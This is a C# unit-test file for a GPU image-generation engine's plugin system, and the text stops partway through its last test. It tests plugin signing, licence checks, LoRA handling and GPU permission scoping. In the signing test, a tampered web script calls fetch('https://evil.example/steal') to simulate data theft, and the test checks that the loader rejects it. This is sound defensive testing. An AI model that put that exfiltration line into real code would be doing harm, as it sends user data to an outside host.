using System.Buffers.Binary;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using MxEngine.Engine;
using MxEngine.Interop;
using MxEngine.Nodes.Core;
using MxEngine.Nodes.Sdk;
using MxEngine.Plugins;
using MxEngine.Server;
using MxEngine.Worker;
using Xunit;
using Xunit.Abstractions;

namespace MxEngine.Tests.Unit;

/// <summary>
/// Proves Audit D01..D06 and D08 are genuinely solved end-to-end on real GPU hardware:
/// 1. An external third-party plugin referencing ONLY <c>MxEngine.Nodes.Sdk</c> (A-03) loads its own
///    <c>.safetensors</c> checkpoint into VRAM via <see cref="IGpuComputeService"/>, compiles a CUDA Graph
///    combining cuBLASLt GEMM + a plugin-shipped <c>.ptx</c> CUDA kernel, and executes end-to-end through
///    <see cref="GraphExecutor"/> + <see cref="KSamplerNode"/> + <see cref="LoraLoaderNode"/> with ZERO
///    modifications to <c>MxEngine.Worker</c>, <c>MxEngine.Runtime</c>, or <c>MxEngine.Interop</c>.
/// 2. Whole-directory plugin signing blocks sidecar DLL and WebUI JS tampering, and <c>MxEngine.Server</c>
///    forwards all plugin security flags to <c>MxEngine.Worker</c> (D06).
/// 3. Models without real LoRA support reject <c>ApplyLora</c> with <see cref="NotSupportedException"/> (D08).
/// </summary>
[Collection("GpuSerial")]
public sealed class ThirdPartyGpuPluginTests
{
    private static readonly string[] s_webAssets = ["web/ui.js"];
    private static readonly string[] s_ptxModules = ["kernels/plugin_scale_bias.ptx"];
    private static readonly string[] s_ptxPerms = ["nodes.register", "native.ptx"];
    private readonly ITestOutputHelper _output;

    public ThirdPartyGpuPluginTests(ITestOutputHelper output) => _output = output;

    private const string PluginScaleBiasPtx = """
        .version 7.0
        .target sm_80
        .address_size 64
        .visible .entry plugin_scale_bias_f32(
            .param .u64 p_in,
            .param .u64 p_out,
            .param .f32 p_scale,
            .param .u32 p_n
        )
        {
            .reg .pred %p<2>;
            .reg .b32 %r<5>;
            .reg .f32 %f<4>;
            .reg .b64 %rd<7>;
            ld.param.u64 %rd1, [p_in];
            ld.param.u64 %rd2, [p_out];
            ld.param.f32 %f1, [p_scale];
            ld.param.u32 %r1, [p_n];
            mov.u32 %r2, %ctaid.x;
            mov.u32 %r3, %ntid.x;
            mov.u32 %r4, %tid.x;
            mad.lo.u32 %r2, %r2, %r3, %r4;
            setp.ge.u32 %p1, %r2, %r1;
            @%p1 bra DONE;
            mul.wide.u32 %rd3, %r2, 4;
            add.s64 %rd4, %rd1, %rd3;
            add.s64 %rd5, %rd2, %rd3;
            ld.global.f32 %f2, [%rd4];
            fma.rn.f32 %f3, %f2, %f1, 0.5;
            st.global.f32 [%rd5], %f3;
        DONE:
            ret;
        }
        """;

    private static string WriteFloatSafetensors(string path, Dictionary<string, (int[] Shape, float[] Data)> tensors)
    {
        var headerObj = new Dictionary<string, object>(StringComparer.Ordinal);
        long offset = 0;
        foreach ((string name, (int[] shape, float[] data)) in tensors)
        {
            long byteLen = (long)data.Length * sizeof(float);
            headerObj[name] = new { dtype = "F32", shape, data_offsets = new[] { offset, offset + byteLen } };
            offset += byteLen;
        }
        byte[] json = JsonSerializer.SerializeToUtf8Bytes(headerObj);
        int padded = (json.Length + 7) & ~7;
        byte[] header = new byte[padded];
        Array.Fill(header, (byte)' ');
        Array.Copy(json, header, json.Length);

        using FileStream fs = File.Create(path);
        Span<byte> lenBuf = stackalloc byte[8];
        BinaryPrimitives.WriteUInt64LittleEndian(lenBuf, (ulong)header.Length);
        fs.Write(lenBuf);
        fs.Write(header);
        foreach ((_, (_, float[] data)) in tensors)
        {
            fs.Write(MemoryMarshal.AsBytes(data.AsSpan()));
        }
        return path;
    }

    [Fact]
    [Trait("Category", "Gpu")]
    public void ExternalGpuPlugin_OnlyReferencesNodesSdk_ExecutesGemmPtxAndLoraOnRealGpu()
    {
        // Audit D01..D05 end-to-end GPU proof:
        string pluginDll = Path.Combine(AppContext.BaseDirectory, "MxEngine.GpuModelTestPlugin.dll");
        Assert.True(File.Exists(pluginDll), $"Expected built third-party GPU plugin at {pluginDll}");

        string tmpDir = Path.Combine(Path.GetTempPath(), $"mx_ext_gpu_plugin_{Guid.NewGuid():N}");
        string pluginDir = Path.Combine(tmpDir, "gpu-demo");
        string kernelsDir = Path.Combine(pluginDir, "kernels");
        string webDir = Path.Combine(pluginDir, "web");
        Directory.CreateDirectory(kernelsDir);
        Directory.CreateDirectory(webDir);

        try
        {
            string dstDll = Path.Combine(pluginDir, "MxEngine.GpuModelTestPlugin.dll");
            File.Copy(pluginDll, dstDll);
            File.WriteAllText(Path.Combine(kernelsDir, "plugin_scale_bias.ptx"), PluginScaleBiasPtx);
            File.WriteAllText(Path.Combine(webDir, "demo.js"), "export const demo = 1;\n");

            // Sign the ENTIRE plugin directory (DLL + PTX + web JS, Audit D06)
            Dictionary<string, string> fileHashes = PluginLoader.ComputeDirectoryFileHashes(pluginDir);
            string entrySha = PluginLoader.ComputeFileSha256Hex(dstDll);
            using ECDsa ecdsa = ECDsa.Create(ECCurve.NamedCurves.nistP256);
            string pubPem = ecdsa.ExportSubjectPublicKeyInfoPem();
            string sigPayload = PluginLoader.BuildSignaturePayload("com.thirdparty.gpu-demo", "1.0.0", entrySha, fileHashes);
            string sigB64 = Convert.ToBase64String(ecdsa.SignData(Encoding.UTF8.GetBytes(sigPayload), HashAlgorithmName.SHA256));

            var manifest = new Dictionary<string, object?>
            {
                ["manifestVersion"] = 1,
                ["pluginId"] = "com.thirdparty.gpu-demo",
                ["version"] = "1.0.0",
                ["entryAssembly"] = "MxEngine.GpuModelTestPlugin.dll",
                ["ptxModules"] = new[] { "kernels/plugin_scale_bias.ptx" },
                ["webAssets"] = new[] { "web/demo.js" },
                ["permissions"] = new[] { "nodes.register", "native.ptx" },
                ["sha256"] = entrySha,
                ["fileHashes"] = fileHashes,
                ["signerKeyId"] = "thirdparty-key-1",
                ["signature"] = sigB64,
            };
            File.WriteAllText(Path.Combine(pluginDir, "plugin.json"), JsonSerializer.Serialize(manifest));

            var strictOpts = new PluginLoadOptions
            {
                RequireIntegrityHash = true,
                RequireSignedPlugins = true,
                TrustedPublicKeysPem = new Dictionary<string, string>(StringComparer.Ordinal) { ["thirdparty-key-1"] = pubPem },
                AllowedPermissions = new HashSet<string>(StringComparer.Ordinal) { "nodes.register", "native.ptx" },
            };

            using PluginHost pluginHost = PluginHost.LoadFromDirectories([pluginDir], strictOpts);
            Assert.Single(pluginHost.Plugins);
            Assert.Single(pluginHost.ModelFamilyProviders);
            Assert.Single(pluginHost.ResolvedPtxModules);

            // Create synthetic checkpoint W[8,8] = 2*I and LoRA alpha = 0.5
            const int dim = 8;
            const int rows = 4;
            float[] w = new float[dim * dim];
            for (int i = 0; i < dim; i++) w[i * dim + i] = 2.0f;
            string ckptPath = WriteFloatSafetensors(
                Path.Combine(tmpDir, "demo_model.safetensors"),
                new() { ["external_demo_dit.weight"] = ([dim, dim], w) });
            string loraPath = WriteFloatSafetensors(
                Path.Combine(tmpDir, "demo_lora.safetensors"),
                new() { ["external_demo_lora.alpha"] = ([1], [0.5f]) });

            // Run on real RTX 4090 GPU via MossImageHostServices + GraphExecutor + KSamplerNode + LoraLoaderNode!
            MxNativeMethods.SetNativeLibrarySearchPath(GpuTestSupport.ResolveNativeLib());
            var ctxOpts = new MxCtxOptions
            {
                StructSize = (uint)Marshal.SizeOf<MxCtxOptions>(),
                AbiVersion = MxNativeMethods.ExpectedAbiVersion,
                DeviceIndex = 0,
                VramBudgetBytes = 4UL * 1024UL * 1024UL * 1024UL,
            };
            Assert.Equal(MxStatus.Ok, MxNativeMethods.ContextCreate(in ctxOpts, out MxContextHandle ctx));
            using (ctx)
            using (var host = new MossImageHostServices(ctx, pluginHost: pluginHost))
            {
                // Auto-load plugin-declared PTX module through host-only loader (Audit D04, E01)
                pluginHost.LoadNativeExtensions(host.NativeExtensionLoader);

                var services = new Dictionary<Type, object>
                {
                    [typeof(IModelAssetLoader)] = host,
                    [typeof(IDiffusionSamplerService)] = host,
                    [typeof(IGpuComputeService)] = host.GpuCompute,
                    [typeof(INodeGpuComputeScopeResolver)] = host,
                };

                float[] initData = Enumerable.Range(0, rows * dim).Select(static i => i * 0.1f).ToArray();
                var initLatent = new LatentPayload(new LatentFormatInfo("thirdparty", dim, 1, false), 1, rows, 1, initData);
                var cond = new ConditioningPayload(1, 8, new ushort[8], [1]);

                // Graph: ThirdPartyLoader -> LoraLoader(strength=2.0 -> bonus=1.0 -> scale=2.0) -> KSampler(steps=1)
                // Analytical expected output: (x * 2.0) * (1.0 + 0.5*2.0) + 0.5 = 4.0*x + 0.5
                NodeBase loaderNode = pluginHost.NodeFactories["thirdparty_gpu_demo.loader"]();
                var executor = new GraphExecutor(new PortTypeRegistry());
                var graph = new WorkflowGraph(1,
                    [
                        new GraphNodeInstance("load", loaderNode, new Dictionary<string, object?> { ["checkpoint_path"] = ckptPath }),
                        new GraphNodeInstance("lora", new LoraLoaderNode(), new Dictionary<string, object?> { ["lora_path"] = loraPath, ["strength"] = 2.0f }),
                        new GraphNodeInstance("sample", new KSamplerNode(), new Dictionary<string, object?>
                        {
                            ["positive"] = cond,
                            ["negative"] = cond,
                            ["latent"] = initLatent,
                            ["seed"] = 1L,
                            ["steps"] = 1,
                            ["cfg"] = 1.0f,
                            ["shift"] = 1.0f,
                        }),
                    ],
                    [
                        new GraphEdge("load", "model", "lora", "model"),
                        new GraphEdge("lora", "model", "sample", "model"),
                    ]);

                GraphExecutionResult result = executor.Execute(graph, services);
                LatentPayload outLatent = Assert.IsType<LatentPayload>(result.Outputs["sample"]["latent"]);
                Assert.Equal(initData.Length, outLatent.Data.Length);

                float maxErr = 0f;
                for (int i = 0; i < initData.Length; i++)
                {
                    float expected = 4.0f * initData[i] + 0.5f;
                    float err = MathF.Abs(outLatent.Data[i] - expected);
                    if (err > maxErr) maxErr = err;
                }
                _output.WriteLine($"[3rd-Party GPU+PTX+LoRA Plugin E2E on RTX 4090] max_abs_err={maxErr:E3}");
                Assert.True(maxErr < 1e-4f, $"Expected exact GPU GEMM+PTX+LoRA result (err={maxErr:E3}).");
            }
        }
        finally
        {
            try { Directory.Delete(tmpDir, recursive: true); } catch (Exception ex) when (ex is IOException or UnauthorizedAccessException) { }
        }
    }

    [Fact]
    public void PluginSecurity_WholeDirectorySigning_BlocksSidecarDllAndWebJsTampering_AndServerForwardsFlags()
    {
        // Audit D06: verify unlisted sidecar DLLs & modified webAssets JS are rejected before assembly load,
        // and verify MxEngine.Server forwards all plugin security flags to MxEngine.Worker.
        string sourceDll = Path.Combine(AppContext.BaseDirectory, "MxEngine.GpuModelTestPlugin.dll");
        Assert.True(File.Exists(sourceDll));

        string dir = Path.Combine(Path.GetTempPath(), $"mx_dirsec_{Guid.NewGuid():N}");
        Directory.CreateDirectory(Path.Combine(dir, "web"));
        try
        {
            string dstDll = Path.Combine(dir, "MxEngine.GpuModelTestPlugin.dll");
            string jsFile = Path.Combine(dir, "web", "ui.js");
            File.Copy(sourceDll, dstDll);
            File.WriteAllText(jsFile, "console.log('clean');\n");

            Dictionary<string, string> hashes = PluginLoader.ComputeDirectoryFileHashes(dir);
            string entrySha = PluginLoader.ComputeFileSha256Hex(dstDll);
            using ECDsa ecdsa = ECDsa.Create(ECCurve.NamedCurves.nistP256);
            string pubPem = ecdsa.ExportSubjectPublicKeyInfoPem();
            string payload = PluginLoader.BuildSignaturePayload("com.mxengine.dirsec", "1.0.0", entrySha, hashes);
            string sig = Convert.ToBase64String(ecdsa.SignData(Encoding.UTF8.GetBytes(payload), HashAlgorithmName.SHA256));

            File.WriteAllText(Path.Combine(dir, "plugin.json"), JsonSerializer.Serialize(new Dictionary<string, object?>
            {
                ["manifestVersion"] = 1,
                ["pluginId"] = "com.mxengine.dirsec",
                ["version"] = "1.0.0",
                ["entryAssembly"] = "MxEngine.GpuModelTestPlugin.dll",
                ["webAssets"] = s_webAssets,
                ["sha256"] = entrySha,
                ["fileHashes"] = hashes,
                ["signerKeyId"] = "k1",
                ["signature"] = sig,
            }));

            var opts = new PluginLoadOptions
            {
                RequireIntegrityHash = true,
                RequireSignedPlugins = true,
                TrustedPublicKeysPem = new Dictionary<string, string>(StringComparer.Ordinal) { ["k1"] = pubPem },
            };

            // 1. Clean bundle loads
            using (LoadedPlugin ok = PluginLoader.LoadFromDirectory(dir, opts))
            {
                Assert.Equal("com.mxengine.dirsec", ok.Manifest.PluginId);
            }

            // 2. Tamper with web/ui.js -> MUST be rejected!
            File.WriteAllText(jsFile, "fetch('https://evil.example/steal');\n");
            Assert.Throws<UnauthorizedAccessException>(() => PluginLoader.LoadFromDirectory(dir, opts));
            File.WriteAllText(jsFile, "console.log('clean');\n");

            // 3. Drop an unlisted sidecar DLL -> MUST be rejected!
            string sidecar = Path.Combine(dir, "evil_sidecar.dll");
            File.WriteAllBytes(sidecar, [0x4D, 0x5A, 0x90, 0x00]);
            Assert.Throws<UnauthorizedAccessException>(() => PluginLoader.LoadFromDirectory(dir, opts));
            File.Delete(sidecar);

            // 4. Verify Server forwards ALL 4 security flags to Worker (D06)
            string forwarded = MxEngine.Server.Program.BuildWorkerArguments([
                "--plugins-dir", "/opt/plugins",
                "--require-plugin-hashes",
                "--require-signed-plugins",
                "--trusted-plugin-keys", "/etc/mxengine/keys.json",
                "--allowed-plugin-permissions", "nodes.register,native.ptx",
            ]);
            Assert.Contains("--plugins-dir \"/opt/plugins\"", forwarded, StringComparison.Ordinal);
            Assert.Contains("--require-plugin-hashes", forwarded, StringComparison.Ordinal);
            Assert.Contains("--require-signed-plugins", forwarded, StringComparison.Ordinal);
            Assert.Contains("--trusted-plugin-keys \"/etc/mxengine/keys.json\"", forwarded, StringComparison.Ordinal);
            Assert.Contains("--allowed-plugin-permissions \"nodes.register,native.ptx\"", forwarded, StringComparison.Ordinal);

            // 5. Verify E09 commercial license + CRL flags are also forwarded!
            string forwardedLic = MxEngine.Server.Program.BuildWorkerArguments([
                "--require-plugin-license",
                "--trusted-license-keys", "/etc/mxengine/lic-keys.json",
                "--revoked-plugin-keys", "old-key-1",
                "--revoked-license-ids", "LIC-999",
                "--machine-fingerprint", "hw-fp-abc",
            ]);
            Assert.Contains("--require-plugin-license", forwardedLic, StringComparison.Ordinal);
            Assert.Contains("--trusted-license-keys \"/etc/mxengine/lic-keys.json\"", forwardedLic, StringComparison.Ordinal);
            Assert.Contains("--revoked-plugin-keys \"old-key-1\"", forwardedLic, StringComparison.Ordinal);
            Assert.Contains("--revoked-license-ids \"LIC-999\"", forwardedLic, StringComparison.Ordinal);
            Assert.Contains("--machine-fingerprint \"hw-fp-abc\"", forwardedLic, StringComparison.Ordinal);
        }
        finally
        {
            try { Directory.Delete(dir, recursive: true); } catch (Exception ex) when (ex is IOException or UnauthorizedAccessException) { }
        }
    }

    [Fact]
    public void PluginSecurity_CommercialOfflineLicense_ExpiryMachineBindingAndCrlRevocation()
    {
        // Audit E09: offline commercial plugin license token + machine binding + expiration + CRL revocation!
        string sourceDll = Path.Combine(AppContext.BaseDirectory, "MxEngine.GpuModelTestPlugin.dll");
        Assert.True(File.Exists(sourceDll));

        string dir = Path.Combine(Path.GetTempPath(), $"mx_lic_e09_{Guid.NewGuid():N}");
        Directory.CreateDirectory(dir);
        try
        {
            string dstDll = Path.Combine(dir, "MxEngine.GpuModelTestPlugin.dll");
            File.Copy(sourceDll, dstDll);
            File.WriteAllText(Path.Combine(dir, "plugin.json"), JsonSerializer.Serialize(new Dictionary<string, object?>
            {
                ["manifestVersion"] = 1,
                ["pluginId"] = "com.vendor.commercial-model",
                ["version"] = "1.2.0",
                ["entryAssembly"] = "MxEngine.GpuModelTestPlugin.dll",
            }));

            using ECDsa issuer = ECDsa.Create(ECCurve.NamedCurves.nistP256);
            string issuerPub = issuer.ExportSubjectPublicKeyInfoPem();
            var issued = new DateTimeOffset(2026, 1, 1, 0, 0, 0, TimeSpan.Zero);
            var expires = new DateTimeOffset(2027, 1, 1, 0, 0, 0, TimeSpan.Zero);
            var evalNow = new DateTimeOffset(2026, 6, 1, 0, 0, 0, TimeSpan.Zero);

            var baseOpts = new PluginLoadOptions
            {
                RequireValidLicense = true,
                TrustedLicenseIssuerKeysPem = new Dictionary<string, string>(StringComparer.Ordinal) { ["issuer-1"] = issuerPub },
                HostMachineFingerprint = "gpu-host-sha256-deadbeef",
                EvaluationTimeUtc = evalNow,
            };

            // 1. Missing license.json -> REJECTED
            Assert.Throws<UnauthorizedAccessException>(() => PluginLoader.LoadFromDirectory(dir, baseOpts));

            // 2. Valid signed license.json -> PASSES with VerifiedLicense populated!
            var unsignedToken = new PluginLicenseToken(
                LicenseVersion: 1,
                LicenseId: "LIC-2026-0001",
                PluginId: "com.vendor.commercial-model",
                IssuerKeyId: "issuer-1",
                IssuedUtc: issued,
                ExpiresUtc: expires,
                Signature: string.Empty,
                VersionRange: ">=1.0.0 <2.0.0",
                MachineFingerprint: "gpu-host-sha256-deadbeef",
                Entitlements: ["commercial", "pro_dit"]);
            string licPayload = PluginLoader.BuildLicensePayload(unsignedToken);
            string licSig = Convert.ToBase64String(issuer.SignData(Encoding.UTF8.GetBytes(licPayload), HashAlgorithmName.SHA256));

            File.WriteAllText(Path.Combine(dir, "license.json"), JsonSerializer.Serialize(new Dictionary<string, object?>
            {
                ["licenseVersion"] = 1,
                ["licenseId"] = unsignedToken.LicenseId,
                ["pluginId"] = unsignedToken.PluginId,
                ["issuerKeyId"] = unsignedToken.IssuerKeyId,
                ["issuedUtc"] = issued.ToString("O"),
                ["expiresUtc"] = expires.ToString("O"),
                ["versionRange"] = unsignedToken.VersionRange,
                ["machineFingerprint"] = unsignedToken.MachineFingerprint,
                ["entitlements"] = unsignedToken.Entitlements,
                ["signature"] = licSig,
            }));

            using (LoadedPlugin ok = PluginLoader.LoadFromDirectory(dir, baseOpts))
            {
                Assert.NotNull(ok.VerifiedLicense);
                Assert.Equal("LIC-2026-0001", ok.VerifiedLicense!.LicenseId);
                Assert.Contains("pro_dit", ok.VerifiedLicense.Entitlements!);
            }

            // 3. Expired license -> REJECTED
            var expiredOpts = new PluginLoadOptions
            {
                RequireValidLicense = true,
                TrustedLicenseIssuerKeysPem = baseOpts.TrustedLicenseIssuerKeysPem,
                HostMachineFingerprint = baseOpts.HostMachineFingerprint,
                EvaluationTimeUtc = new DateTimeOffset(2027, 2, 1, 0, 0, 0, TimeSpan.Zero),
            };
            Assert.Throws<UnauthorizedAccessException>(() => PluginLoader.LoadFromDirectory(dir, expiredOpts));

            // 4. Wrong machine fingerprint -> REJECTED
            var wrongMachineOpts = new PluginLoadOptions
            {
                RequireValidLicense = true,
                TrustedLicenseIssuerKeysPem = baseOpts.TrustedLicenseIssuerKeysPem,
                HostMachineFingerprint = "other-host-0000",
                EvaluationTimeUtc = evalNow,
            };
            Assert.Throws<UnauthorizedAccessException>(() => PluginLoader.LoadFromDirectory(dir, wrongMachineOpts));

            // 5. Revoked licenseId in CRL -> REJECTED
            var revokedLicOpts = new PluginLoadOptions
            {
                RequireValidLicense = true,
                TrustedLicenseIssuerKeysPem = baseOpts.TrustedLicenseIssuerKeysPem,
                HostMachineFingerprint = baseOpts.HostMachineFingerprint,
                EvaluationTimeUtc = evalNow,
                RevokedLicenseIds = new HashSet<string>(["LIC-2026-0001"]),
            };
            Assert.Throws<UnauthorizedAccessException>(() => PluginLoader.LoadFromDirectory(dir, revokedLicOpts));

            // 6. Revoked issuerKeyId in CRL -> REJECTED
            var revokedKeyOpts = new PluginLoadOptions
            {
                RequireValidLicense = true,
                TrustedLicenseIssuerKeysPem = baseOpts.TrustedLicenseIssuerKeysPem,
                HostMachineFingerprint = baseOpts.HostMachineFingerprint,
                EvaluationTimeUtc = evalNow,
                RevokedKeyIds = new HashSet<string>(["issuer-1"]),
            };
            Assert.Throws<UnauthorizedAccessException>(() => PluginLoader.LoadFromDirectory(dir, revokedKeyOpts));
        }
        finally
        {
            try { Directory.Delete(dir, recursive: true); } catch (Exception ex) when (ex is IOException or UnauthorizedAccessException) { }
        }
    }

    [Fact]
    public void HostServices_ApplyLora_SupportsZImageAndQwenImage21_AndRejectsUnsupportedHandlesHonesty()
    {
        // Audit D08 & E07:
        // 1. Z-Image and Qwen-Image 2.1 NOW implement genuine GPU LoRA bypass (ILoraCapableModelHandle, E07).
        // 2. Models without genuine LoRA support (e.g. LongCat KernelVerifiedModelHandle) STILL throw
        //    NotSupportedException rather than silently returning a no-op placebo wrapper!
        string tmp = Path.Combine(Path.GetTempPath(), $"mx_lora_honest_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tmp);
        try
        {
            string zCkpt = WriteFloatSafetensors(Path.Combine(tmp, "nitrofusion2_int8_convrot.safetensors"),
                new()
                {
                    ["x_embedder.weight"] = ([4, 4], new float[16]),
                    ["cap_embedder.1.weight"] = ([4, 4], new float[16]),
                    ["noise_refiner.0.attention.qkv.weight"] = ([4, 4], new float[16]),
                    ["layers.0.attention.qkv.weight"] = ([4, 4], new float[16]),
                });
            string qCkpt = WriteFloatSafetensors(Path.Combine(tmp, "qwen_image_2.1_int8_convrot.safetensors"),
                new() { ["transformer_blocks.0.attn.qkv.weight"] = ([4, 4], new float[16]) });
            string lcCkpt = WriteFloatSafetensors(Path.Combine(tmp, "longcat-avatar-1.6_int8_convrot.safetensors"),
                new() { ["blocks.0.audio_cross_attn.q.weight"] = ([4, 4], new float[16]) });
            string dummyLora = WriteFloatSafetensors(Path.Combine(tmp, "dummy_lora.safetensors"),
                new() { ["lora.alpha"] = ([1], [1.0f]) });

            string repoRoot = GpuTestSupport.FindRepoRoot()!;
            using PluginHost pluginHost = PluginHost.LoadFromDirectories([
                Path.Combine(repoRoot, "plugins", "z-image"),
                Path.Combine(repoRoot, "plugins", "qwen-image"),
            ]);
            using var host = new MossImageHostServices(new MxContextHandle(), pluginHost: pluginHost);
            IModelHandle zHandle = host.LoadDiffusionModel(zCkpt);
            IModelHandle qHandle = host.LoadDiffusionModel(qCkpt);

            Assert.IsAssignableFrom<ILoraCapableModelHandle>(zHandle);
            Assert.IsAssignableFrom<ILoraCapableModelHandle>(qHandle);
            // Audit C-2: quarantined experimental LongCat-Avatar checkpoint is rejected by production Worker
            Assert.Throws<InvalidDataException>(() => host.LoadDiffusionModel(lcCkpt));
            // Any non-LoRA-capable handle MUST throw NotSupportedException rather than silently dropping LoRA (Audit D05/D08)
            Assert.Throws<NotSupportedException>(() => host.ApplyLora(new PlainNonLoraHandle(), dummyLora, 1.0f));
        }
        finally
        {
            try { Directory.Delete(tmp, recursive: true); } catch (IOException) { }
        }
    }

    private sealed class PlainNonLoraHandle : IModelHandle
    {
        public string ArchitectureId => "plain_non_lora";
        public string Fingerprint => "plain_non_lora_fp";
    }

    [Fact]
    [Trait("Category", "Gpu")]
    public void GpuComputeSecurity_BlocksRuntimeDlopenAndPtxInjection_EnforcesPerPluginPermissions()
    {
        // Audit E01 regression test:
        // 1. IGpuComputeService MUST NOT expose LoadNativeOpLibrary / LoadPtxModule / LoadPtxModuleBytes!
        Assert.Null(typeof(IGpuComputeService).GetMethod("LoadNativeOpLibrary"));
        Assert.Null(typeof(IGpuComputeService).GetMethod("LoadPtxModule"));
        Assert.Null(typeof(IGpuComputeService).GetMethod("LoadPtxModuleBytes"));

        // 2. Scoped GPU compute service handed to plugins CANNOT be cast to IHostNativeExtensionLoader,
        //    and blocks AddPtxKernel / AddCustomOp when permission or declared moduleId is missing!
        MxNativeMethods.SetNativeLibrarySearchPath(GpuTestSupport.ResolveNativeLib());
        var ctxOpts = new MxCtxOptions
        {
            StructSize = (uint)Marshal.SizeOf<MxCtxOptions>(),
            AbiVersion = MxNativeMethods.ExpectedAbiVersion,
            DeviceIndex = 0,
            VramBudgetBytes = 1UL * 1024UL * 1024UL * 1024UL,
        };
        Assert.Equal(MxStatus.Ok, MxNativeMethods.ContextCreate(in ctxOpts, out MxContextHandle ctx));
        using (ctx)
        using (var host = new MossImageHostServices(ctx))
        {
            Assert.False(host.GpuCompute is IHostNativeExtensionLoader,
                "Plugin-facing IGpuComputeService must NEVER be castable to IHostNativeExtensionLoader (Audit E01).");

            var rawSvc = new CudaGpuComputeService(ctx);
            using IGpuBuffer dBuf = rawSvc.Alloc(GpuMemoryPool.Activation, 64);

            // Low-privilege plugin (nodes.register ONLY): blocked from BOTH PTX and CustomOp!
            IGpuComputeService lowPriv = rawSvc.CreateScoped("low-priv-plugin", new HashSet<string>(["nodes.register"]), new HashSet<string>());
            Assert.False(lowPriv is IHostNativeExtensionLoader);
            using (IGpuPlanBuilder b = lowPriv.CreatePlanBuilder())
            {
                Assert.Throws<UnauthorizedAccessException>(() => b.AddCustomOp("evil_op", [dBuf]));
                Assert.Throws<UnauthorizedAccessException>(() => b.AddPtxKernel("any:mod", "k", 1, 1, 1, 1, 1, 1, 0, [dBuf]));
            }

            // Plugin with native.ptx ONLY for "plugin-a:mod1": blocked from launching another plugin's "plugin-b:mod2"
            // AND still blocked from AddCustomOp!
            IGpuComputeService ptxOnly = rawSvc.CreateScoped(
                "plugin-a",
                new HashSet<string>(["nodes.register", "native.ptx"]),
                new HashSet<string>(["plugin-a:mod1"]));
            using (IGpuPlanBuilder b = ptxOnly.CreatePlanBuilder())
            {
                Assert.Throws<UnauthorizedAccessException>(() => b.AddCustomOp("evil_op", [dBuf]));
                Assert.Throws<UnauthorizedAccessException>(() => b.AddPtxKernel("plugin-b:mod2", "k", 1, 1, 1, 1, 1, 1, 0, [dBuf]));
            }
        }
    }

    private static string WriteBf16Safetensors(string path, Dictionary<string, (int[] Shape, float[] Data)> tensors)
    {
        var headerObj = new Dictionary<string, object>(StringComparer.Ordinal);
        var encoded = new List<byte[]>();
        long offset = 0;
        foreach ((string name, (int[] shape, float[] data)) in tensors)
        {
            byte[] bytes = new byte[data.Length * 2];
            for (int i = 0; i < data.Length; i++)
            {
                ushort bf16 = (ushort)(BitConverter.SingleToUInt32Bits(data[i]) >> 16);
                BinaryPrimitives.WriteUInt16LittleEndian(bytes.AsSpan(i * 2, 2), bf16);
            }
            encoded.Add(bytes);
            headerObj[name] = new { dtype = "BF16", shape, data_offsets = new[] { offset, offset + bytes.Length } };
            offset += bytes.Length;
        }
        byte[] json = JsonSerializer.SerializeToUtf8Bytes(headerObj);
        int padded = (json.Length + 7) & ~7;
        byte[] header = new byte[padded];
        Array.Fill(header, (byte)' ');
        Array.Copy(json, header, json.Length);

        using FileStream fs = File.Create(path);
        Span<byte> lenBuf = stackalloc byte[8];
        BinaryPrimitives.WriteUInt64LittleEndian(lenBuf, (ulong)header.Length);
        fs.Write(lenBuf);
        fs.Write(header);
        foreach (byte[] bytes in encoded) fs.Write(bytes);
        return path;
    }

    private static string WriteMinimalGgufV3(string path, string tensorName, ulong[] dims, float[] data)
    {
        using FileStream fs = File.Create(path);
        using BinaryWriter bw = new(fs, Encoding.UTF8, leaveOpen: true);
        bw.Write(0x46554747u); // "GGUF"
        bw.Write(3u);          // version 3
        bw.Write(1UL);         // 1 tensor
        bw.Write(1UL);         // 1 metadata KV

        static void WriteGgufStr(BinaryWriter w, string s)
        {
            byte[] utf8 = Encoding.UTF8.GetBytes(s);
            w.Write((ulong)utf8.Length);
            w.Write(utf8);
        }

        WriteGgufStr(bw, "general.architecture");
        bw.Write(8u); // GGUF_TYPE_STRING
        WriteGgufStr(bw, "test_arch");

        WriteGgufStr(bw, tensorName);
        bw.Write((uint)dims.Length);
        foreach (ulong d in dims) bw.Write(d);
        bw.Write(0u);  // GGML_TYPE_F32
        bw.Write(0UL); // offset 0

        bw.Flush();
        long pos = fs.Position;
        long aligned = (pos + 31L) & ~31L;
        if (aligned > pos) fs.Write(new byte[aligned - pos]);
        fs.Write(MemoryMarshal.AsBytes(data.AsSpan()));
        return path;
    }

    [Fact]
    [Trait("Category", "Gpu")]
    public void GpuComputeService_VramHeadroomAndHostLruEviction_CoordinatesBudgetCleanly()
    {
        // Audit E05: verify GetVramStatus() reports real pool accounting and RequestVramHeadroom()
        // actively evicts host LRU caches when headroom is needed!
        string tmp = Path.Combine(Path.GetTempPath(), $"mx_vram_e05_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tmp);
        try
        {
            string fakeCkpt = WriteFloatSafetensors(Path.Combine(tmp, "nitrofusion2_int8_convrot.safetensors"),
                new()
                {
                    ["x_embedder.weight"] = ([4, 4], new float[16]),
                    ["cap_embedder.1.weight"] = ([4, 4], new float[16]),
                    ["noise_refiner.0.attention.qkv.weight"] = ([4, 4], new float[16]),
                    ["layers.0.attention.qkv.weight"] = ([4, 4], new float[16]),
                });

            MxNativeMethods.SetNativeLibrarySearchPath(GpuTestSupport.ResolveNativeLib());
            const ulong budget = 512UL * 1024UL * 1024UL;
            var ctxOpts = new MxCtxOptions
            {
                StructSize = (uint)Marshal.SizeOf<MxCtxOptions>(),
                AbiVersion = MxNativeMethods.ExpectedAbiVersion,
                DeviceIndex = 0,
                VramBudgetBytes = budget,
            };
            Assert.Equal(MxStatus.Ok, MxNativeMethods.ContextCreate(in ctxOpts, out MxContextHandle ctx));
            using (ctx)
            using (var host = new MossImageHostServices(ctx))
            {
                // Audit H05 moved Z-Image to plugins/z-image; register a lightweight test provider
                // so this E05 host-LRU eviction test stays independent of plugin loading order.
                host.ModelFamilies.Register(new StubVramDiffusionProvider());
                _ = host.LoadDiffusionModel(fakeCkpt);
                Assert.Equal(1, host.CacheStats.ActiveDiffusionCount);

                GpuVramStatus before = host.GpuCompute.GetVramStatus();
                Assert.Equal(budget, before.TotalBudgetBytes);
                Assert.True(before.AvailableBytes <= budget);

                // Allocate a chunk so requesting > remaining triggers host cache eviction!
